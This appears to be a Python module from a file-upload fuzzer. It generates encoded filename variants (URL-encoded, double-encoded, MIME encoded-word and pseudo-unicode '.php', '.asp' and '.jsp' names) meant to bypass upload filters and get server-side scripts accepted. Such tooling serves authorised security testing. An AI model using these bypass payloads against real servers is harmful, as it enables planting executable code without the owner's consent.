# -*- coding: utf-8 -*-
"""编码绕过策略"""

import base64

from .base import FuzzStrategy
from ..utils.helpers import extract_filename_parts
from ..utils.constants import BACKEND_LANGUAGES


class EncodingStrategy(FuzzStrategy):
    name = "encoding"
    description = "Encoding-based bypass techniques"
    category = "encoding"

    def generate(self, template, filename, extension, content_type):
        _, _, filename_match = extract_filename_parts(template)
        if not filename_match:
            return

        base_name = filename.rsplit('.', 1)[0] if '.' in filename else filename

        for lang in self.config.target_languages:
            ext = BACKEND_LANGUAGES[lang][0]
            full_name = "{}.{}".format(base_name, ext)

            url_patterns = [
                '{}.%70%68%70'.format(base_name) if ext == 'php' else None,
                '{}.%61%73%70'.format(base_name) if ext == 'asp' else None,
                '{}.%6a%73%70'.format(base_name) if ext == 'jsp' else None,
            ]

            for pattern in url_patterns:
                if pattern:
                    yield self._replace_filename(template, filename_match, pattern)

            double_encoded = '{}.%2570%2568%2570'.format(base_name) if ext == 'php' else None
            if double_encoded:
                yield self._replace_filename(template, filename_match, double_encoded)

            try:
                b64_name = base64.b64encode(full_name.encode('utf-8')).decode('utf-8')
                mime_patterns = [
                    '=?utf-8?B?{}?='.format(b64_name),
                    '=?utf-8?Q?{}?='.format(full_name.replace('.', '=2E')),
                ]

                for pattern in mime_patterns:
                    yield self._replace_filename(template, filename_match, pattern)
            except Exception:
                pass

            unicode_patterns = [
                '{}.p\u0068p'.format(base_name) if ext == 'php' else None,
                '{}.ph\u0070'.format(base_name) if ext == 'php' else None,
            ]

            for pattern in unicode_patterns:
                if pattern:
                    yield self._replace_filename(template, filename_match, pattern)
